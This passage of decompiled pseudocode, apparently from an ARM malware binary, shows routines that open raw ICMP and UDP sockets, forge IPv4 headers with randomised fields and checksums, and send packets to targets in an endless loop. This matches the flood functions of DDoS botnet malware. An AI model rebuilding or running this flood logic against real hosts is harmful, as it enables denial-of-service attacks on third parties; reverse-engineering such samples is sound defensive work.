        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
    }
    uVar31 = 0;
    local_80 = 0;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x03') {
          if (*(undefined2 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined2 *)0x0) {
            local_80 = FUN_0005d280(**(undefined2 **)(pcVar24 + iVar15 * 0xc + 4));
            goto LAB_0003b268;
          }
          break;
        }
        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
      local_80 = 0;
    }
LAB_0003b268:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x04') {
          if (*(undefined2 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined2 *)0x0) {
            uVar31 = FUN_0005d280(**(undefined2 **)(pcVar24 + iVar15 * 0xc + 4));
            goto LAB_0003b2c4;
          }
          break;
        }
        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
      uVar31 = 0;
    }
LAB_0003b2c4:
    if (*(int *)(param_1 + 0x10) < 1) {
      bVar1 = false;
      iVar15 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x05') {
          if (*(undefined4 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined4 *)0x0) {
            cVar3 = FUN_0005d278(**(undefined4 **)(pcVar24 + iVar15 * 0xc + 4));
            bVar1 = cVar3 == '\0';
            goto LAB_0003b33c;
          }
          break;
        }
        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
      bVar1 = false;
LAB_0003b33c:
      iVar15 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar15) {
      iVar16 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x06') {
          local_44 = 0;
          local_6c = *(int *)(pcVar24 + iVar16 * 0xc + 4);
          uVar28 = *(uint *)(pcVar24 + iVar16 * 0xc + 8);
          if (bVar1) goto LAB_0003b3b4;
          goto LAB_0003b3ec;
        }
        iVar16 = iVar16 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (iVar15 != iVar16);
    }
    local_6c = 0;
    uVar28 = 0;
    if (bVar1) {
LAB_0003b3b4:
      uVar17 = uVar28;
      if (local_6c == 0) {
        uVar17 = uVar34;
      }
      local_44 = FUN_00039f44(uVar17 & 0xffff,local_80,uVar31,local_6c,&local_34);
    }
    else {
      local_44 = 0;
      local_6c = 0;
    }
  }
LAB_0003b3ec:
  iVar15 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar15 != 0) && (iVar16 = FUN_0005d44c(2,3,1), iVar16 != -1)) {
    local_38 = 1;
    iVar5 = FUN_0005d34c(iVar16,0,3,&local_38,4);
    if (iVar5 != -1) {
      iVar5 = *(int *)(param_1 + 0xc);
      if (0 < iVar5) {
        iVar38 = 0;
        iVar35 = 0;
        do {
          iVar5 = *(int *)(param_1 + 0x14);
          puVar6 = (undefined1 *)FUN_0005aa20(0x5e6,1);
          *(undefined1 **)(iVar15 + iVar35 * 4) = puVar6;
          FUN_00061140(puVar6 + 1,0,0x5e5);
          *(undefined2 *)(puVar6 + 8) = 0x640;
          *puVar6 = 0x45;
          *(short *)(puVar6 + 4) = (short)DAT_00086880 + (short)DAT_00086868;
          uVar29 = DAT_00086870 ^ DAT_00086880;
          uVar25 = DAT_00086874 ^ DAT_00086884;
          uVar17 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar17 ^ DAT_00086870 << 0x11;
          DAT_00086880 = uVar25 << 0xd | uVar29 >> 0x13;
          DAT_00086884 = uVar29 << 0xd | uVar25 >> 0x13;
          uVar21 = DAT_0008687c ^ DAT_0008686c;
          DAT_0008687c = uVar21 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          DAT_00086874 = uVar21 ^ DAT_00086874;
          DAT_00086868 = uVar29 ^ DAT_00086868;
          DAT_0008686c = uVar25 ^ DAT_0008686c;
          DAT_00086870 = uVar17 ^ DAT_00086870;
          uVar4 = FUN_0005d1a8((local_34 & 0xffff) + 0x1c & 0xffff);
          uVar18 = *(undefined4 *)(iVar5 + iVar38);
          *(undefined2 *)(puVar6 + 2) = uVar4;
          *(undefined4 *)(puVar6 + 0x10) = uVar18;
          uVar18 = FUN_00051bac();
          *(undefined4 *)(puVar6 + 0xc) = uVar18;
          *(undefined4 *)(puVar6 + 0x14) = 8;
          iVar38 = iVar38 + 0x18;
          iVar35 = iVar35 + 1;
          *(short *)(puVar6 + 0x18) = (short)DAT_00086880 + (short)DAT_00086868;
          uVar17 = DAT_00086870 ^ DAT_00086880;
          uVar22 = uVar17 ^ DAT_00086868;
          uVar21 = DAT_00086874 ^ DAT_00086884;
          uVar29 = uVar21 << 0xd | uVar17 >> 0x13;
          *(short *)(puVar6 + 0x1a) = (short)uVar29 + (short)uVar22;
          uVar25 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
          uVar26 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870 << 0x11 ^ uVar22;
          uVar32 = uVar26 ^ uVar25;
          DAT_00086878 = uVar26 ^ uVar25 << 0x11;
          uVar26 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
          uVar30 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf) ^
                   uVar21 ^ DAT_0008686c;
          DAT_00086874 = uVar30 ^ uVar26;
          uVar17 = uVar26 ^ (uVar17 << 0xd | uVar21 >> 0x13);
          DAT_0008686c = uVar17 ^ uVar21 ^ DAT_0008686c;
          uVar29 = uVar25 ^ uVar29;
          DAT_0008687c = uVar30 ^ (uVar26 << 0x11 | uVar25 >> 0xf);
          iVar5 = *(int *)(param_1 + 0xc);
          DAT_00086868 = uVar29 ^ uVar22;
          DAT_00086880 = uVar17 << 0xd | uVar29 >> 0x13;
          DAT_00086884 = uVar29 << 0xd | uVar17 >> 0x13;
          DAT_00086870 = uVar32;
        } while (iVar35 < iVar5);
      }
      if (local_6c == 0) {
        uVar28 = uVar34;
      }
      uVar28 = uVar28 & 0xffff;
      uVar34 = local_80;
      if (uVar31 == 0) {
        uVar34 = uVar28;
      }
      if (local_80 == 0) {
        uVar34 = uVar28;
      }
      do {
        do {
        } while (iVar5 < 1);
        iVar35 = 0;
        do {
          puVar27 = (uint *)(*(int *)(param_1 + 0x14) + iVar35 * 0x18);
          if ((char)puVar27[1] != ' ') {
            bVar33 = 0x20 - (char)puVar27[1];
            uVar21 = FUN_0005d1a0(-1 << (uint)bVar33);
            uVar26 = DAT_00086870 ^ DAT_00086880;
            uVar22 = DAT_00086874 ^ DAT_00086884;
            uVar25 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar25 ^ DAT_00086870 << 0x11;
            DAT_00086884 = uVar26 << 0xd | uVar22 >> 0x13;
            uVar17 = DAT_00086874 << 0x11;
            DAT_00086874 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^ (uVar17 | DAT_00086870 >> 0xf);
            uVar29 = puVar27[3];
            uVar17 = DAT_00086880 + DAT_00086868;
            DAT_00086868 = uVar26 ^ DAT_00086868;
            DAT_0008686c = uVar22 ^ DAT_0008686c;
            DAT_00086870 = uVar25 ^ DAT_00086870;
            DAT_00086880 = uVar22 << 0xd | uVar26 >> 0x13;
            uVar17 = FUN_0005d1a0(uVar17 & ~(-1 << (uint)bVar33));
            uVar17 = uVar17 | uVar29 & uVar21;
            puVar27[3] = uVar17;
            *puVar27 = uVar17;
          }
          puVar39 = *(undefined2 **)(iVar15 + iVar35 * 4);
          uVar17 = local_34;
          if (!bVar1) {
            if (local_6c == 0) {
              uVar17 = uVar34;
              if (local_80 != 0 && local_80 < uVar31) {
                uVar29 = DAT_0008687c ^ DAT_0008686c;
                uVar21 = DAT_00086878 ^ DAT_00086868;
                DAT_00086878 = uVar21 ^ DAT_00086870 << 0x11;
                uVar25 = DAT_00086870 ^ DAT_00086880;
                bVar41 = CARRY4(DAT_00086880,DAT_00086868);
                iVar38 = DAT_00086880 + DAT_00086868;
                uVar17 = DAT_00086874 ^ DAT_00086884;
                DAT_0008687c = uVar29 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                DAT_00086880 = uVar17 << 0xd | uVar25 >> 0x13;
                iVar5 = DAT_00086884 + DAT_0008686c;
                DAT_00086884 = uVar25 << 0xd | uVar17 >> 0x13;
                DAT_00086868 = uVar25 ^ DAT_00086868;
                DAT_0008686c = uVar17 ^ DAT_0008686c;
                DAT_00086870 = uVar21 ^ DAT_00086870;
                DAT_00086874 = uVar29 ^ DAT_00086874;
                FUN_00037430(iVar38,iVar5 + (uint)bVar41,(uVar31 - local_80) + 1,
                             (uint)(0xfffffffe < uVar31 - local_80) - (uint)(uVar31 < local_80));
                uVar17 = extraout_r2 + local_80;
              }
              local_34 = uVar17;
              local_44 = thunk_FUN_0005b8cc(uVar17);
              if (local_44 == 0) goto LAB_0003b970;
              uVar25 = 0;
              uVar21 = DAT_00086868;
              if (uVar17 < 8) {
                if (uVar17 != 0) {
LAB_0003ba18:
                  uVar21 = DAT_00086878 ^ DAT_00086868;
                  uVar26 = DAT_0008687c ^ DAT_0008686c;
                  DAT_00086878 = uVar21 ^ DAT_00086870 << 0x11;
                  uVar29 = DAT_00086870 ^ DAT_00086880;
                  uVar22 = DAT_00086874 ^ DAT_00086884;
                  DAT_0008687c = uVar26 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                  local_30 = DAT_00086880 + DAT_00086868;
                  local_2c = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                  DAT_00086868 = uVar29 ^ DAT_00086868;
                  DAT_0008686c = uVar22 ^ DAT_0008686c;
                  DAT_00086870 = uVar21 ^ DAT_00086870;
                  DAT_00086874 = uVar26 ^ DAT_00086874;
                  DAT_00086880 = uVar22 << 0xd | uVar29 >> 0x13;
                  DAT_00086884 = uVar29 << 0xd | uVar22 >> 0x13;
                  FUN_00036ed0(local_44 + uVar25,&local_30,uVar17 - uVar25);
                }
              }
              else {
                do {
                  *(int *)(local_44 + uVar25) = DAT_00086880 + uVar21;
                  uVar26 = DAT_0008687c ^ DAT_0008686c;
                  uVar22 = DAT_00086874 ^ DAT_00086884;
                  ((int *)(local_44 + uVar25))[1] =
                       DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,uVar21);
                  DAT_0008686c = uVar22 ^ DAT_0008686c;
                  DAT_0008687c = uVar26 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                  uVar29 = DAT_00086870 ^ DAT_00086880;
                  DAT_00086868 = uVar29 ^ uVar21;
                  DAT_00086874 = uVar26 ^ DAT_00086874;
                  DAT_00086884 = uVar29 << 0xd | uVar22 >> 0x13;
                  DAT_00086880 = uVar22 << 0xd | uVar29 >> 0x13;
                  uVar21 = DAT_00086878 ^ uVar21;
                  DAT_00086878 = uVar21 ^ DAT_00086870 << 0x11;
                  DAT_00086870 = uVar21 ^ DAT_00086870;
                  uVar29 = uVar25 + 0x10;
                  uVar25 = uVar25 + 8;
                  uVar21 = DAT_00086868;
                } while (uVar29 <= uVar17);
                if (uVar25 < uVar17) goto LAB_0003ba18;
              }
            }
            else {
              local_34 = uVar28;
              local_44 = thunk_FUN_0005b8cc(uVar28);
              if (local_44 != 0) {
                FUN_00036ed0(local_44,local_6c,uVar28);
                goto LAB_0003babc;
              }
LAB_0003b970:
              local_44 = 0;
            }
LAB_0003babc:
            uVar17 = local_34;
            FUN_00036ed0(puVar39 + 0xe,local_44,local_34);
          }
          *(uint *)(puVar39 + 8) = *puVar27;
          uVar32 = DAT_00086880;
          uVar25 = DAT_0008686c;
          uVar21 = DAT_00086868;
          puVar39[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar30 = DAT_0008687c;
          uVar26 = DAT_00086878;
          uVar22 = DAT_00086874;
          uVar29 = DAT_00086870;
          uVar32 = DAT_00086870 ^ uVar32;
          uVar19 = DAT_00086874 ^ DAT_00086884;
          uVar36 = uVar19 << 0xd | uVar32 >> 0x13;
          uVar40 = uVar32 ^ uVar21;
          uVar18 = FUN_0005d1a8(uVar17 + 0x1c & 0xffff);
          puVar39[5] = 0;
          puVar39[0xc] = (short)uVar36 + (short)uVar40;
          uVar26 = uVar26 ^ uVar21;
          uVar23 = uVar26 ^ uVar29;
          uVar36 = uVar23 ^ uVar36;
          uVar21 = uVar26 ^ uVar29 << 0x11 ^ uVar40;
          uVar40 = uVar36 ^ uVar40;
          uVar26 = uVar21 ^ uVar23;
          uVar37 = uVar21 ^ uVar23 << 0x11 ^ uVar40;
          DAT_00086878 = uVar37 ^ uVar26 << 0x11;
          puVar39[1] = (short)uVar18;
          uVar30 = uVar30 ^ uVar25;
          uVar21 = uVar30 ^ uVar22;
          uVar25 = uVar19 ^ uVar25;
          uVar29 = uVar30 ^ (uVar22 << 0x11 | uVar29 >> 0xf) ^ uVar25;
          uVar30 = uVar21 ^ (uVar32 << 0xd | uVar19 >> 0x13);
          uVar25 = uVar30 ^ uVar25;
          uVar22 = uVar29 ^ (uVar21 << 0x11 | uVar23 >> 0xf) ^ uVar25;
          uVar29 = uVar29 ^ uVar21;
          DAT_00086874 = uVar22 ^ uVar29;
          DAT_00086870 = uVar37 ^ uVar26;
          DAT_0008687c = uVar22 ^ (uVar29 << 0x11 | uVar26 >> 0xf);
          uVar29 = uVar29 ^ (uVar36 << 0xd | uVar30 >> 0x13);
          DAT_0008686c = uVar29 ^ uVar25;
          uVar21 = uVar30 << 0xd | uVar36 >> 0x13;
          uVar26 = uVar26 ^ uVar21;
          DAT_00086868 = uVar26 ^ uVar40;
          DAT_00086884 = uVar26 << 0xd | uVar29 >> 0x13;
          DAT_00086880 = uVar29 << 0xd | uVar26 >> 0x13;
          puVar39[0xd] = (short)uVar21 + (short)uVar40;
          iVar5 = FUN_0005d280(*puVar39);
          iVar38 = FUN_0005d280(puVar39[1]);
          iVar7 = FUN_0005d280(puVar39[2]);
          iVar8 = FUN_0005d280(puVar39[3]);
          iVar9 = FUN_0005d280(puVar39[4]);
          iVar10 = FUN_0005d280(puVar39[5]);
          iVar11 = FUN_0005d280(puVar39[6]);
          iVar12 = FUN_0005d280(puVar39[7]);
          iVar13 = FUN_0005d280(puVar39[8]);
          iVar14 = FUN_0005d280(puVar39[9]);
          uVar21 = iVar5 + iVar38 + iVar7 + iVar8 + iVar9 + iVar10 + iVar11 + iVar12 + iVar13 +
                   iVar14;
          if (0xffff < uVar21) {
            do {
              uVar21 = (uVar21 >> 0x10) + (uVar21 & 0xffff);
            } while (uVar21 >> 0x10 != 0);
          }
          puVar39[5] = ~(ushort)uVar21;
          uVar21 = 0;
          puVar39[0xb] = 0;
          pbVar2 = (byte *)(puVar39 + 10);
          for (uVar17 = uVar17 + 8; 1 < uVar17; uVar17 = uVar17 - 2) {
            iVar5 = FUN_0005d280(*(undefined2 *)pbVar2);
            uVar21 = uVar21 + iVar5;
            pbVar2 = pbVar2 + 2;
          }
          if (uVar17 != 0) {
            uVar21 = uVar21 + *pbVar2;
          }
          if (0xffff < uVar21) {
            do {
              uVar21 = (uVar21 >> 0x10) + (uVar21 & 0xffff);
            } while (uVar21 >> 0x10 != 0);
          }
          puVar39[0xb] = ~(ushort)uVar21;
          uVar18 = FUN_0005d280(uVar18);
          FUN_0005d31c(iVar16,puVar39,uVar18,0,puVar27 + 2,0x10);
          if (!bVar1) {
            thunk_FUN_0005ae1c(local_44);
          }
          iVar5 = *(int *)(param_1 + 0xc);
          iVar35 = iVar35 + 1;
        } while (iVar35 < iVar5);
      } while( true );
    }
    FUN_00062d9c(iVar16);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003bda4 @ 0003bda4
// ---------------------------------------------------------

void FUN_0003bda4(int param_1)

{
  bool bVar1;
  char cVar2;
  undefined2 uVar3;
  ushort uVar4;
  int iVar5;
  undefined2 *puVar6;
  undefined4 uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  ushort *puVar22;
  char *pcVar23;
  uint uVar24;
  uint uVar25;
  int extraout_r2;
  char *pcVar26;
  uint uVar27;
  int iVar28;
  uint uVar29;
  uint uVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  byte bVar34;
  uint uVar35;
  uint *puVar36;
  uint uVar37;
  ushort *puVar38;
  bool bVar39;
  undefined1 auVar40 [16];
  undefined8 uVar41;
  uint local_a4;
  int local_94;
  uint local_8c;
  uint local_88;
  uint local_7c;
  uint local_78;
  int local_58;
  uint local_48;
  uint local_40;
  uint local_3c;
  undefined4 local_38;
  uint local_34;
  int local_30;
  int local_2c;
  
  pcVar26 = *(char **)(param_1 + 0x18);
  local_34 = 0;
  if (pcVar26 == (char *)0x0) {
    local_94 = 0;
    uVar31 = 0x200;
    uVar27 = 0;
    local_3c = 0;
    local_8c = 0;
    local_58 = 0;
    local_88 = 0;
    local_a4 = 0;
    bVar1 = false;
  }
  else {
    local_88 = 0;
    local_8c = 0;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar20 = 0;
      pcVar23 = pcVar26;
      do {
        if (*pcVar23 == '\0') {
          if (*(undefined2 **)(pcVar26 + iVar20 * 0xc + 4) != (undefined2 *)0x0) {
            local_8c = FUN_0005d280(**(undefined2 **)(pcVar26 + iVar20 * 0xc + 4));
            goto LAB_0003be58;
          }
          break;
        }
        iVar20 = iVar20 + 1;
        pcVar23 = pcVar23 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar20);
      local_8c = 0;
    }
LAB_0003be58:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar20 = 0;
      pcVar23 = pcVar26;
      do {
        if (*pcVar23 == '\x01') {
          if (*(undefined2 **)(pcVar26 + iVar20 * 0xc + 4) != (undefined2 *)0x0) {
            local_88 = FUN_0005d280(**(undefined2 **)(pcVar26 + iVar20 * 0xc + 4));
            goto LAB_0003beb4;
          }
          break;
        }
        iVar20 = iVar20 + 1;
        pcVar23 = pcVar23 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar20);
      local_88 = 0;
    }
LAB_0003beb4:
    uVar31 = 0x200;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar20 = 0;
      pcVar23 = pcVar26;
      do {
        if (*pcVar23 == '\x02') {
          if (*(undefined2 **)(pcVar26 + iVar20 * 0xc + 4) != (undefined2 *)0x0) {
            uVar31 = FUN_0005d280(**(undefined2 **)(pcVar26 + iVar20 * 0xc + 4));
          }
          break;
        }
        iVar20 = iVar20 + 1;
        pcVar23 = pcVar23 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar20);
    }
    local_3c = 0;
    local_a4 = 0;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar20 = 0;
      pcVar23 = pcVar26;
      do {
        if (*pcVar23 == '\x03') {
          if (*(undefined2 **)(pcVar26 + iVar20 * 0xc + 4) != (undefined2 *)0x0) {
            local_a4 = FUN_0005d280(**(undefined2 **)(pcVar26 + iVar20 * 0xc + 4));
            goto LAB_0003bf7c;
          }
          break;
        }
        iVar20 = iVar20 + 1;
        pcVar23 = pcVar23 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar20);
      local_a4 = 0;
    }
LAB_0003bf7c:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar20 = 0;
      pcVar23 = pcVar26;
      do {
        if (*pcVar23 == '\x04') {
          if (*(undefined2 **)(pcVar26 + iVar20 * 0xc + 4) != (undefined2 *)0x0) {
            local_3c = FUN_0005d280(**(undefined2 **)(pcVar26 + iVar20 * 0xc + 4));
            goto LAB_0003bfd8;
          }
          break;
        }
        iVar20 = iVar20 + 1;
        pcVar23 = pcVar23 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar20);
      local_3c = 0;
    }
LAB_0003bfd8:
    if (*(int *)(param_1 + 0x10) < 1) {
      bVar1 = false;
      iVar20 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar20 = 0;
      pcVar23 = pcVar26;
      do {
        if (*pcVar23 == '\x05') {
          if (*(undefined4 **)(pcVar26 + iVar20 * 0xc + 4) != (undefined4 *)0x0) {
            cVar2 = FUN_0005d278(**(undefined4 **)(pcVar26 + iVar20 * 0xc + 4));
            bVar1 = cVar2 == '\0';
            goto LAB_0003c050;
          }
          break;
        }
        iVar20 = iVar20 + 1;
        pcVar23 = pcVar23 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar20);
      bVar1 = false;
LAB_0003c050:
      iVar20 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar20) {
      iVar21 = 0;
      pcVar23 = pcVar26;
      do {
        if (*pcVar23 == '\x06') {
          local_58 = 0;
          local_94 = *(int *)(pcVar26 + iVar21 * 0xc + 4);
          uVar27 = *(uint *)(pcVar26 + iVar21 * 0xc + 8);
          if (bVar1) goto LAB_0003c0c8;
          goto LAB_0003c100;
        }
        iVar21 = iVar21 + 1;
        pcVar23 = pcVar23 + 0xc;
      } while (iVar20 != iVar21);
    }
    local_94 = 0;
    uVar27 = 0;
    if (bVar1) {
LAB_0003c0c8:
      uVar8 = uVar27;
      if (local_94 == 0) {
        uVar8 = uVar31;
      }
      local_58 = FUN_00039f44(uVar8 & 0xffff,local_a4,local_3c,local_94,&local_34);
    }
    else {
      local_58 = 0;
      local_94 = 0;
    }
  }
LAB_0003c100:
  iVar20 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar20 != 0) && (iVar21 = FUN_0005d44c(2,3,0x11), iVar21 != -1)) {
    local_38 = 1;
    iVar5 = FUN_0005d34c(iVar21,0,3,&local_38,4);
    if (iVar5 != -1) {
      iVar5 = *(int *)(param_1 + 0xc);
      if (0 < iVar5) {
        uVar8 = uVar27;
        if (local_94 == 0) {
          uVar8 = uVar31;
        }
        iVar28 = 0;
        do {
          puVar6 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar20 + iVar28 * 4) = puVar6;
          FUN_00061140(puVar6 + 1,0,0x5e4);
          puVar6[4] = 0x440;
          *puVar6 = 0x45;
          uVar7 = FUN_00051bac();
          *(undefined4 *)(puVar6 + 6) = uVar7;
          puVar6[0xe] = 0x1140;
          puVar6[10] = 0x45;
          if (bVar1) {
            local_58 = FUN_00039f44(uVar8 & 0xffff,local_a4,local_3c,local_94,&local_34);
            FUN_00036ed0(puVar6 + 0x18,local_58,local_34);
          }
          iVar28 = iVar28 + 1;
          iVar5 = *(int *)(param_1 + 0xc);
        } while (iVar28 < iVar5);
      }
      if (local_94 == 0) {
        uVar27 = uVar31;
      }
      uVar27 = uVar27 & 0xffff;
      uVar31 = local_a4;
      if (local_3c == 0) {
        uVar31 = uVar27;
      }
      if (local_a4 == 0) {
        uVar31 = uVar27;
      }
      do {
        do {
        } while (iVar5 < 1);
        iVar28 = 0;
        do {
          puVar36 = (uint *)(*(int *)(param_1 + 0x14) + iVar28 * 0x18);
          if ((char)puVar36[1] != ' ') {
            bVar34 = 0x20 - (char)puVar36[1];
            uVar8 = FUN_0005d1a0(-1 << (uint)bVar34);
            uVar32 = DAT_00086870 ^ DAT_00086880;
            uVar29 = DAT_00086874 ^ DAT_00086884;
            uVar24 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar24 ^ DAT_00086870 << 0x11;
            uVar37 = DAT_0008687c ^ DAT_0008686c;
            DAT_00086884 = uVar32 << 0xd | uVar29 >> 0x13;
            DAT_0008687c = uVar37 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            uVar25 = puVar36[3];
            uVar9 = DAT_00086880 + DAT_00086868;
            DAT_00086868 = uVar32 ^ DAT_00086868;
            DAT_0008686c = uVar29 ^ DAT_0008686c;
            DAT_00086870 = uVar24 ^ DAT_00086870;
            DAT_00086874 = uVar37 ^ DAT_00086874;
            DAT_00086880 = uVar29 << 0xd | uVar32 >> 0x13;
            uVar9 = FUN_0005d1a0(uVar9 & ~(-1 << (uint)bVar34));
            uVar9 = uVar9 | uVar25 & uVar8;
            puVar36[3] = uVar9;
            *puVar36 = uVar9;
          }
          puVar6 = *(undefined2 **)(iVar20 + iVar28 * 4);
          if (bVar1) {
            local_40 = local_34;
          }
          else {
            if (local_94 == 0) {
              uVar8 = uVar31;
              if (local_a4 != 0 && local_a4 < local_3c) {
                uVar9 = DAT_00086878 ^ DAT_00086868;
                DAT_00086878 = uVar9 ^ DAT_00086870 << 0x11;
                uVar24 = DAT_00086870 ^ DAT_00086880;
                uVar25 = DAT_0008687c ^ DAT_0008686c;
                uVar8 = DAT_00086874 ^ DAT_00086884;
                DAT_0008687c = uVar25 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                bVar39 = CARRY4(DAT_00086880,DAT_00086868);
                iVar10 = DAT_00086880 + DAT_00086868;
                iVar5 = DAT_00086884 + DAT_0008686c;
                DAT_00086868 = uVar24 ^ DAT_00086868;
                DAT_0008686c = uVar8 ^ DAT_0008686c;
                DAT_00086870 = uVar9 ^ DAT_00086870;
                DAT_00086874 = uVar25 ^ DAT_00086874;
                DAT_00086880 = uVar8 << 0xd | uVar24 >> 0x13;
                DAT_00086884 = uVar24 << 0xd | uVar8 >> 0x13;
                FUN_00037430(iVar10,iVar5 + (uint)bVar39,(local_3c - local_a4) + 1,
                             (uint)(0xfffffffe < local_3c - local_a4) - (uint)(local_3c < local_a4))
                ;
                uVar8 = extraout_r2 + local_a4;
              }
              local_34 = uVar8;
              local_58 = thunk_FUN_0005b8cc(uVar8);
              if (local_58 == 0) goto LAB_0003c554;
              uVar24 = 0;
              uVar9 = DAT_00086868;
              if (uVar8 < 8) {
                if (uVar8 != 0) {
LAB_0003c5fc:
                  uVar9 = DAT_00086878 ^ DAT_00086868;
                  uVar29 = DAT_00086870 ^ DAT_00086880;
                  uVar25 = DAT_0008687c ^ DAT_0008686c;
                  DAT_00086878 = uVar9 ^ DAT_00086870 << 0x11;
                  uVar32 = DAT_00086874 ^ DAT_00086884;
                  DAT_0008687c = uVar25 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                  local_30 = DAT_00086880 + DAT_00086868;
                  local_2c = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                  DAT_00086868 = uVar29 ^ DAT_00086868;
                  DAT_0008686c = uVar32 ^ DAT_0008686c;
                  DAT_00086870 = uVar9 ^ DAT_00086870;
                  DAT_00086874 = uVar25 ^ DAT_00086874;
                  DAT_00086880 = uVar32 << 0xd | uVar29 >> 0x13;
                  DAT_00086884 = uVar29 << 0xd | uVar32 >> 0x13;
                  FUN_00036ed0(local_58 + uVar24,&local_30,uVar8 - uVar24);
                }
              }
              else {
                do {
                  *(int *)(local_58 + uVar24) = DAT_00086880 + uVar9;
                  uVar29 = DAT_00086874 ^ DAT_00086884;
                  ((int *)(local_58 + uVar24))[1] =
                       DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,uVar9);
                  uVar25 = DAT_00086874 << 0x11;
                  DAT_00086874 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
                  DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^ (uVar25 | DAT_00086870 >> 0xf);
                  uVar25 = DAT_00086870 ^ DAT_00086880;
                  DAT_0008686c = uVar29 ^ DAT_0008686c;
                  DAT_00086884 = uVar25 << 0xd | uVar29 >> 0x13;
                  DAT_00086880 = uVar29 << 0xd | uVar25 >> 0x13;
                  DAT_00086868 = uVar25 ^ uVar9;
                  uVar9 = DAT_00086878 ^ uVar9;
                  DAT_00086878 = uVar9 ^ DAT_00086870 << 0x11;
                  DAT_00086870 = uVar9 ^ DAT_00086870;
                  uVar25 = uVar24 + 0x10;
                  uVar24 = uVar24 + 8;
                  uVar9 = DAT_00086868;
                } while (uVar25 <= uVar8);
                if (uVar24 < uVar8) goto LAB_0003c5fc;
              }
            }
            else {
              local_34 = uVar27;
              local_58 = thunk_FUN_0005b8cc(uVar27);
              if (local_58 != 0) {
                FUN_00036ed0(local_58,local_94,uVar27);
                goto LAB_0003c6a0;
              }
LAB_0003c554:
              local_58 = 0;
            }
LAB_0003c6a0:
            local_40 = local_34;
            FUN_00036ed0(puVar6 + 0x18,local_58);
          }
          uVar37 = *puVar36;
          *(uint *)(puVar6 + 8) = uVar37;
          puVar38 = puVar6 + 0x14;
          puVar6[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar30 = DAT_00086874 ^ DAT_00086884;
          uVar25 = DAT_00086870 ^ DAT_00086880;
          uVar24 = uVar25 ^ DAT_00086868;
          uVar8 = uVar30 << 0xd | uVar25 >> 0x13;
          uVar35 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
          uVar32 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
          uVar9 = uVar35 ^ uVar8;
          puVar6[0xc] = (short)uVar8 + (short)uVar24;
          uVar33 = uVar32 ^ (uVar25 << 0xd | uVar30 >> 0x13);
          local_48 = uVar9 << 0xd | uVar33 >> 0x13;
